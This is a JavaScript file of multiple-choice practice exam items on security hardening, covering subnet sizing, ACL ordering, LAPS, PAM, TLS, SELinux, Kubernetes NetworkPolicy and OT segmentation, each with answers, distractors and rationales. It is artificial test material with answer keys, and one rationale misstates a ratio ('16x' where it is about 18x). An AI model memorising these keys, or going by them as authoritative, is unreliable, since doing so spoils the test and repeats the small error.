    prompt: 'An analyst needs to size a dedicated microsegmented jump-host subnet capable of addressing `12` hardened PAM bastion hosts (`plus standard IPv4 network and broadcast addresses`, on-premises router). Which smallest IPv4 CIDR prefix accommodates `12` hosts without wasting address space?',
    answer: '`/28` (`16` total addresses, `14` usable hosts).',
    distractors: [
      '`/29` (`8` total addresses, `6` usable hosts).',
      '`/30` (`4` total addresses, `2` usable hosts).',
      '`/24` (`256` total addresses, `254` usable hosts).',
    ],
    rationale: 'Standard on-premises IPv4 usable hosts = `2^(32 - prefix) - 2`: `/29` yields only `6` hosts (too small for `12`), whereas **`/28` yields `2^4 - 2 = 14` usable hosts**, fitting `12` hardened jump servers cleanly.',
    wrongReasons: [
      '`/29` provides only `6` usable IPv4 addresses, falling 6 hosts short of the required 12.',
      '`/30` is a point-to-point link subnet with only `2` usable host addresses.',
      '`/24` allocates `254` usable hosts—16x larger than needed when the smallest fitting CIDR was requested.',
    ],
    verify: () => (2 ** (32 - 28)) - 2 === 14 && (2 ** (32 - 29)) - 2 < 12,
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'A stateless router ACL is evaluated **top-down, first-match wins**:\n`10 permit tcp any 10.10.20.0/24 eq 443`\n`20 permit tcp any any eq 3389`\n`30 deny tcp any 10.10.20.0/24 eq 3389`\n`40 deny ip any any`\nWhy are external attackers STILL reaching RDP (`3389`) on `10.10.20.55`?',
    answer: 'Rule `20` (`permit tcp any any eq 3389`) matches first and shadows Rule `30` (`deny ... eq 3389`).',
    distractors: [
      'TCP port `443` in Rule `10` automatically tunnels unencrypted RDP `3389`.',
      'Rule `40` (`deny ip any any`) overrides earlier `permit` statements.',
      'Stateless ACLs evaluate from highest line number (`40`) upward to `10`.',
    ],
    rationale: 'Ordered network ACLs stop at the **first matching rule**: any TCP `3389` packet destined for `10.10.20.55` hits overly broad Rule `20` (`any -> any eq 3389`) and is immediately permitted—rendering specific `deny` Rule `30` dead/shadowed code! Specific denies/jump-host permits must precede broad rules.',
    wrongReasons: [
      'Rule 10 matches destination port 443 only and never permits TCP port 3389.',
      'explicit `deny all` at the bottom only catches packets that did *not* match Rules 10–30.',
      'standard numbered/named ACLs evaluate strictly top-down (`10 -> 20 -> 30 -> 40`).',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'evaluate',
    prompt: 'Lateral ransomware spread abused local workstation-to-workstation SMB (`445`) and WinRM (`5985/5986`) because every corporate laptop shared the exact same local `Administrator` password! Which two Microsoft/enterprise hardening controls neutralize both vectors?',
    answer: 'Deploy **Windows LAPS** (unique randomized vaulted local admin passwords per host) + host firewall rules blocking peer-to-peer workstation SMB/WinRM.',
    distractors: [
      'Add Domain Users to the local `Administrators` group on all laptops.',
      'Disable Windows Defender Firewall on the `Domain` profile for IT convenience.',
      'Enable SMBv1 guest authentication across all office Wi-Fi VLANs.',
    ],
    rationale: '**Windows LAPS** ensures every endpoint has a unique, auto-rotated cryptographic local administrator password stored in AD/Entra (eliminating Pass-the-Hash lateral reuse across laptops), while **Private VLANs / host firewall East-West rules** block lateral workstation-to-workstation `445/3389/5985` connections.',
    wrongReasons: [
      'making every user a local Admin lets any phishing payload dump LSASS and install drivers effortlessly.',
      'disabling the Domain host firewall removes critical East-West lateral isolation between endpoints.',
      'SMBv1 is deprecated and vulnerable to EternalBlue (`MS17-010`) wormable exploitation.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Compare **CIS Benchmarks** against **DISA STIGs** when establishing OS and application configuration hardening baselines.',
    answer: 'CIS Benchmarks provide consensus Level 1 / Level 2 industry baselines; DISA STIGs enforce strict U.S. DoD defense-grade lock-down.',
    distractors: [
      'CIS Benchmarks apply only to consumer Android phones; DISA STIGs apply only to public blogs.',
      'CIS Benchmarks disable all encryption; DISA STIGs require Telnet and FTP.',
      'Neither CIS nor DISA baselines can be audited via automated SCAP tools.',
    ],
    rationale: 'Center for Internet Security (**CIS Benchmarks**) define widely adopted `Level 1` (practical low-disruption hygiene) and `Level 2` (high-security defense-in-depth) profiles, while **DISA STIGs** mandate stringent U.S. Department of Defense controls (such as FIPS 140-3 crypto mode); both support automated SCAP/OpenSCAP auditing.',
    wrongReasons: [
      'CIS and DISA publish baselines across Linux, Windows, cloud, databases, containers, and network gear.',
      'both frameworks explicitly disable cleartext legacy protocols (`Telnet`, `FTP`, `SMBv1`, `TLS 1.0/1.1`).',
      'both CIS and DISA distribute machine-readable XCCDF/OVAL SCAP content.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Point-of-Sale (POS) kiosks in retail stores run a fixed set of `6` signed payment binaries and should NEVER execute unknown `.exe`, `.ps1`, or `.dll` files—even if an attacker exploits a zero-day browser bug. Which endpoint control enforces `"default-deny"` execution?',
    answer: 'Application Allowlisting (`AppLocker` / `Windows Defender Application Control — WDAC` / `fapolicyd`) enforced by publisher certificate/hash.',
    distractors: [
      'Signature-only legacy antivirus blocklisting updated once a month.',
      'Browser popup blockers with default user privileges.',
      'Unauthenticated local guest kiosk accounts with writable `System32`.',
    ],
    rationale: 'Unlike blocklists that try to enumerate millions of bad hashes, **Application Allowlisting (`WDAC` / `AppLocker` / Linux `fapolicyd`)** permits *only* explicitly signed/approved binaries and scripts (blocking unauthorized LOLBin script modes via Constrained Language Mode), neutralizing unknown ransomware/droppers on fixed-function kiosks.',
    wrongReasons: [
      'monthly signature blocklists miss every novel, packed, or fileless payload.',
      'popup blockers do not prevent OS binary or PowerShell execution.',
      'writable `System32` destroys OS integrity and invites trivial persistence.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'A production Kubernetes cluster needs to ensure pods in the `checkout` namespace can **only** accept TCP `8443` from `api-gateway` pods and can **only** initiate outbound TCP `5432` to `orders-db` (`blocking all internet C2 egress and sibling-namespace probing`). Which native Kubernetes resource enforces East-West L3/L4 pod microsegmentation?',
    answer: 'Default-deny ingress + egress **Kubernetes `NetworkPolicy`** (enforced by a CNI like Cilium/Calico) paired with explicit podSelector rules.',
    distractors: [
      'Kubernetes `ConfigMap` storing plaintext environment variables.',
      'HorizontalPodAutoscaler (`HPA`) scaling CPU utilization at 70%.',
      'Docker `EXPOSE 8443` metadata comment inside the `Dockerfile`.',
    ],
    rationale: 'By default, Kubernetes pods run on a flat unrestricted network where any pod can talk to any pod; applying a default-deny ingress/egress **`NetworkPolicy`** (backed by a policy-capable CNI) with explicit `podSelector` / `namespaceSelector` allow rules enforces Zero-Trust East-West microsegmentation and blocks C2 egress.',
    wrongReasons: [
      '`ConfigMap` injects non-secret key-value configuration and enforces zero network filtering.',
      '`HPA` scales pod replica counts under load without restricting network sockets.',
      '`EXPOSE` in a `Dockerfile` is purely documentation metadata and blocks zero ports!',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Before rolling out `48` monthly Windows and Linux kernel patches across `3,000` production payment servers, how should Patch Management structure deployment rings to prevent a faulty vendor patch from causing a global outage?',
    answer: 'Stage across rings (`Lab/Dev -> Canary Pilot Prod [5%] -> Phased Production Waves`) with automated health checks and rollback snapshots.',
    distractors: [
      'Push all 48 patches simultaneously to 100% of production servers at noon Monday with zero backups.',
      'Hold all security patches in Lab QA for nine months before touching any server.',
      'Allow individual end users to uninstall OS kernel updates at will.',
    ],
    rationale: '**Ring-based / Canary phased patch deployment** validates functional/latency health in non-prod and a small `~5%` production canary cohort—paired with pre-patch VM/LVM snapshots or immutable Blue/Green ASG rollbacks—catching vendor regressions rapidly without delaying SLA timelines by months.',
    wrongReasons: [
      'simultaneous 100% unvalidated rollout turns any vendor patch regression into a catastrophic total outage.',
      '9-month QA delays leave CISA KEV and Critical vulnerabilities wide open to attackers.',
      'allowing users to remove security updates destroys patch compliance and re-opens fixed CVEs.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A penetration test shows an attacker who compromised a developer\'s laptop SSH\'d directly (`TCP 22`) into production database servers using cached `~/.ssh/id_rsa` keys that had no passphrase or expiration. Which Privileged Access Management (`PAM`) architecture eliminates standing SSH keys and records full session audit trails?',
    answer: 'Route privileged access through an MFA-enforced **Bastion / PAM Jump Broker** issuing **ephemeral short-lived SSH certificates** (`JIT` access) with session recording.',
    distractors: [
      'Share one passwordless `root` SSH private key across Slack channels.',
      'Move `sshd` from TCP port `22` to TCP port `2222` with static keys.',
      'Disable `/var/log/secure` on database hosts so SSH logins aren\'t logged.',
    ],
    rationale: 'Just-in-Time (**JIT**) PAM brokers + **ephemeral SSH CA certificates** (valid for e.g. `1–4 hours` after FIDO2 MFA + ticket approval) eliminate standing static `~/.ssh` keys on laptops while isolating direct network access to the hardened PAM jump tier and logging every keystroke.',
    wrongReasons: [
      'shared passwordless root keys remove individual accountability and maximize lateral compromise.',
      'port obscurity (`2222`) is discovered by Nmap in milliseconds and leaves stolen static keys valid forever.',
      'disabling SSH auth logs destroys forensic visibility without restricting lateral movement.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'TLS vulnerability scans flag `TLS 1.0`, `TLS 1.1`, and `RC4 / CBC` weak ciphers on an external customer portal. Which TLS protocol and cipher suite configuration meets modern NIST SP 800-52r2 / OWASP hardening standards?',
    answer: 'Enforce **TLS 1.2 (AEAD `AES-GCM` / `ChaCha20-Poly1305` + ECDHE PFS) and TLS 1.3**, disabling SSLv2/3 and TLS 1.0/1.1.',
    distractors: [
      'Enable SSLv3 and TLS 1.0 with `NULL-MD5` export ciphers for legacy IE6.',
      'Disable HTTPS port 443 and serve login forms over HTTP port 80.',
      'Use static RSA key exchange without Ephemeral Diffie-Hellman (`ECDHE`).',
    ],
    rationale: 'Disabling deprecated `SSLv2/v3` and `TLS 1.0/1.1` while enforcing `TLS 1.3` and `TLS 1.2` strictly with **ECDHE** (Perfect Forward Secrecy) and **AEAD** ciphers (`AES-128/256-GCM`, `ChaCha20-Poly1305`) eliminates BEAST, POODLE, SWEET32, RC4, and Lucky13 classes.',
    wrongReasons: [
      'SSLv3/TLS 1.0 and `NULL`/export ciphers are cryptographically broken (`POODLE`, `FREAK`, cleartext).',
      'serving authentication over cleartext HTTP exposes credentials and session cookies to passive sniffing.',
      'static RSA key exchange lacks Perfect Forward Secrecy—if the server private key leaks years later, all recorded PCAPs decrypt!',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'On Linux production servers, security baseline checks verify **SELinux** is set to `Enforcing` (not `Permissive` or `Disabled`). If an attacker exploits a zero-day RCE in `httpd` running in the `httpd_t` SELinux domain, what does `Enforcing` Mandatory Access Control (`MAC`) prevent?',
    answer: 'Confines `httpd_t` strictly to labeled web content (`httpd_sys_content_t`), blocking reads/writes to `/etc/shadow`, `/home`, or SSH keys even if UID permissions are misconfigured.',
    distractors: [
      '`Permissive` mode blocks exploits inline, whereas `Enforcing` only logs warnings.',
      'SELinux automatically rewrites vulnerable PHP SQL queries into prepared statements.',
      'SELinux encrypts external BGP routing announcements across ISP peers.',
    ],
    rationale: 'SELinux (`Enforcing` mode) enforces kernel-level **Mandatory Access Control (`MAC`)** type enforcement independent of Discretionary (`rwx`) permissions—confining compromised daemons (`httpd_t`, `named_t`, containers `container_t`) inside narrow least-privilege sandboxes.',
    wrongReasons: [
      'this reverses `Enforcing` (blocks + logs AVC denials) and `Permissive` (logs AVC denials *without* blocking).',
      'kernel MAC labels confine OS file/socket/process operations rather than rewriting application SQL strings.',
      'SELinux is a local Linux kernel LSM rather than a WAN BGP encryption protocol.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Which set of **HTTP Security Response Headers** mitigates (1) Clickjacking iframe overlays, (2) MIME-sniffing script execution, (3) protocol downgrade to HTTP, and (4) unauthorized inline/external XSS script sources?',
    answer: '`Content-Security-Policy` (`frame-ancestors` + `script-src`), `X-Content-Type-Options: nosniff`, and `Strict-Transport-Security` (`HSTS`).',
    distractors: [
      '`Server: Apache/2.2`, `X-Powered-By: ASP.NET`, and `Access-Control-Allow-Origin: *`.',
      '`Cache-Control: public`, `ETag`, and `Accept-Ranges: bytes`.',
      '`Connection: keep-alive`, `Via`, and `X-Forwarded-Host`.',
    ],
    rationale: '`CSP frame-ancestors \'none\'` (and `X-Frame-Options: DENY`) blocks clickjacking; `X-Content-Type-Options: nosniff` prevents browsers from executing uploaded `text/plain` files as JavaScript; `Strict-Transport-Security` pins HTTPS (`SSLStrip` defense); and `CSP script-src` restricts executable JS sources.',
    wrongReasons: [
      'verbose `Server`/`X-Powered-By` leak version info and wildcard `CORS *` relaxes cross-origin read restrictions.',
      'HTTP caching headers optimize bandwidth without preventing clickjacking, MIME-sniffing, or SSL stripping.',
      'proxy transport headers do not instruct browsers to enforce XSS, HSTS, or framing protections.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'An organization uses Golden VM Images + Ansible, yet Configuration Drift scans show `19` production servers had `PermitRootLogin yes` and `Firewalld stopped` manually edited by on-call engineers troubleshooting a midnight ticket three weeks ago! Which operational pattern eliminates persistent **configuration drift**?',
    answer: 'Enforce **Immutable Infrastructure** (disable ad-hoc SSH snowflaking; redeploy from CI-hardened images) + continuous **desired-state enforcement** (`Ansible/Puppet/Chef/AWS Config`).',
    distractors: [
      'Stop running SCAP configuration scans so manual edits stop generating alerts.',
      'Grant all developers permanent `sudo NOPASSWD: ALL` on production nodes.',
      'Document manual emergency hacks on sticky notes once a year.',
    ],
    rationale: 'Manual "snowflake" emergency edits left un-reverted silently rot security baselines (**configuration drift**); combining **immutable redeployments** (changes merge via Git PR -> CI pipeline -> fresh hardened node) with automated **desired-state drift remediation** guarantees `PermitRootLogin no` and host firewalls stay enforced.',
    wrongReasons: [
      'disabling compliance scans hides dangerous root/firewall exposures without fixing them.',
      'unrestricted passwordless sudo accelerates unmanaged configuration drift and privilege abuse.',
      'annual sticky notes fail to revert live exposed SSH root logins.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'During physical/BIOS endpoint hardening for traveling executives, which three controls work together to prevent an attacker who steals a powered-off laptop from booting a Linux live USB, reading corporate files, or flashing a rogue bootloader?',
    answer: 'Full-Disk Encryption (`BitLocker + TPM 2.0 + pre-boot PIN`), **UEFI Secure Boot**, and a strong **UEFI/BIOS supervisor password** disabling external USB boot.',
    distractors: [
      'Screen-saver timeout set to 15 minutes on an unencrypted NTFS partition.',
      'MAC address filtering on the headquarters office Wi-Fi controller.',
      'Disabling Windows Update while traveling internationally.',
    ],
    rationale: '**BitLocker + TPM + PIN** encrypts the NVMe drive at rest against offline cold-boot/DMA/disk removal; **UEFI Secure Boot** verifies cryptographic signatures on OS bootloaders (`stopping bootkits/Evil Maid`); and a **UEFI firmware password + disabled USB boot** prevents unauthorized boot-order tampering.',
    wrongReasons: [
      'OS screen-lock passwords are trivially bypassed in 30 seconds by mounting an unencrypted drive via live USB.',
      'headquarters Wi-Fi MAC filters provide zero protection to a stolen laptop\'s local SSD in a hotel.',
      'disabling security updates leaves the traveling laptop vulnerable to hotel/coffee-shop network exploits.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Network vulnerability scans discover `SNMPv1 / SNMPv2c` enabled with default community strings **`public`** (read-only) and **`private`** (read-write!) across `28` core switches. Why is `private` on SNMPv2c an emergency Critical exposure, and what replaces it?',
    answer: '`SNMPv2c` sends community strings in **cleartext** and `private` allows remote config overwrites/TFTP dumps; migrate to **`SNMPv3` (`authPriv` SHA-2 + AES)** restricted via management-VLAN ACLs.',
    distractors: [
      '`SNMPv2c` uses RSA-4096 encryption; keep `private` and change UDP port `161` to `162`.',
      'Rename the community string to `admin123` over SNMPv1 and allow `0.0.0.0/0`.',
      'Replace SNMP switch monitoring with cleartext `Telnet` scripts.',
    ],
    rationale: 'SNMPv1/v2c transmit community strings in **plaintext** over UDP `161` and `private` (`RW`) lets an attacker pull full switch running-configs (password hashes, VLANs) or alter ACL/SPAN routing! Disabling v1/v2c and enforcing **`SNMPv3 authPriv`** (authenticated + encrypted) scoped to the NMS IP eliminates both.',
    wrongReasons: [
      'SNMPv1/v2c have *zero* encryption, and UDP 162 is the standard SNMP Trap receiver port.',
      'SNMPv1 still transmits `admin123` in cleartext and exposing `0.0.0.0/0` invites global UDP amplification/hijack.',
      'Telnet also transmits credentials in cleartext (`use SSHv2 + SNMPv3 authPriv`).',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'According to the **Purdue Enterprise Reference Architecture** (`IEC 62443`), how should corporate IT (`Levels 4–5`) exchange telemetry with Industrial OT/SCADA (`Levels 0–3`) so a corporate ransomware outbreak cannot pivot directly into PLC safety controllers?',
    answer: 'Enforce an **Industrial DMZ (`Level 3.5`)** with dual firewalls, brokered historians/jump hosts, or unidirectional **data diodes**—forbidding direct IT-to-OT routing.',
    distractors: [
      'Bridge Level 4 office Wi-Fi and Level 1 PLC VLANs onto a single flat `/16` subnet.',
      'Expose Level 2 HMI VNC consoles directly to the public internet with shared passwords.',
      'Install peer-to-peer file sharing between corporate Exchange servers and PLCs.',
    ],
    rationale: 'IEC 62443 / Purdue segmentation inserts an **Industrial DMZ (`Level 3.5`)** terminating all corporate IT sessions at hardened jump servers/replicated historians (or hardware optical **unidirectional data diodes** pushing telemetry outward only), ensuring zero direct IP paths exist from IT (`L4`) to OT (`L0–L3`).',
    wrongReasons: [
      'flat bridged IT/OT networks allowed ransomware (`WannaCry`/`NotPetya`/Colonial-style pivots) to halt factories immediately.',
      'internet-exposed VNC HMIs with shared passwords hand anonymous attackers physical control of industrial valves.',
      'direct SMB/file sharing from corporate mail servers into PLC zones bridges the exact ransomware path segmentation prevents.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'A cloud architect discovers microservices storing database passwords in plaintext inside `docker-compose.yml` and Kubernetes `Deployment` manifests committed to Git. Which remediation pattern eliminates hardcoded secrets and supports **automated zero-downtime rotation**?',
    answer: 'Fetch dynamic/rotated credentials at runtime from a dedicated **Secrets Manager / HSM Vault** (`AWS Secrets Manager`, `HashiCorp Vault`) authenticated via workload IAM/OIDC identity.',
    distractors: [
      'ROT13-encode the database password before committing `docker-compose.yml` to Git.',
      'Rename the YAML field from `DB_PASSWORD` to `DB_HELPER_TOKEN` in Git.',
      'Email production `.env` files to contractors over unencrypted SMTP.',
    ],
    rationale: 'Dedicated **Secrets Managers** (`HashiCorp Vault`, `AWS Secrets Manager`, `Azure Key Vault`) authenticate workloads via short-lived platform identity (`IRSA`, `SPIFFE/OIDC`), inject secrets into tmpfs/memory at runtime, audit every read, and rotate DB credentials automatically.',
    wrongReasons: [
      '`ROT13` is a trivial Caesar cipher reversible at a glance and leaves secrets in Git history.',
      'renaming variable keys does zero to protect cleartext secret values in version control (`security through obscurity`).',
      'emailing `.env` secrets over SMTP spreads unrotatable plaintext copies across mailboxes.',
    ],
  },
  {
    chapter: 2, topicId: 'CYSA2.5', practiceId: S3, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'A legacy Solaris billing server (`10.30.5.10`) has an unpatchable daemon listening on `TCP 9001` required only by two middleware nodes (`10.20.4.11` and `10.20.4.12`). Do `.11` (`00001011`) and `.12` (`00001100`) fit in a single `/31` CIDR block without exposing extra IPs, or should the firewall ACL explicitly list the two `/32` host objects?',
    answer: '`.11` and `.12` straddle a `/30` boundary (`8–11` vs `12–15`), so list the **two exact `/32` host objects** (`10.20.4.11/32` and `10.20.4.12/32`) rather than an over-broad `/29` (`8–15`)!',
    distractors: [
      '`10.20.4.11/31` covers `.11` and `.12` with zero extra IPs.',
      '`10.20.4.0/24` covers `.11` and `.12` with zero extra host exposure.',
      '`0.0.0.0/0` is required whenever source IP addresses are consecutive.',
    ],
    rationale: 'In binary, `11 = 00001011` (`10.20.4.10/31` covers `.10–.11`) while `12 = 00001100` (`10.20.4.12/31` covers `.12–.13`); trying to wrap both in one CIDR requires `10.20.4.8/29` (`8` IPs: `.8–.15`, exposing `6` extra hosts!). Specifying **two `/32` host rules** enforces true least privilege.',
    wrongReasons: [
      '`/31` blocks align on even boundaries (`.10` and `.11`, or `.12` and `.13`)—never `.11` and `.12`!',
      '`/24` exposes `252` unauthorized neighbor hosts on the subnet to the unpatchable daemon.',
      '`0.0.0.0/0` exposes the vulnerable port to the entire network.',
    ],
    verify: () => ((11 & 0xfe) === 10) && ((12 & 0xfe) === 12) && ((11 & 0xf8) === (12 & 0xf8)),
  },
];

module.exports = { CYSA_ITEMS_D2 };
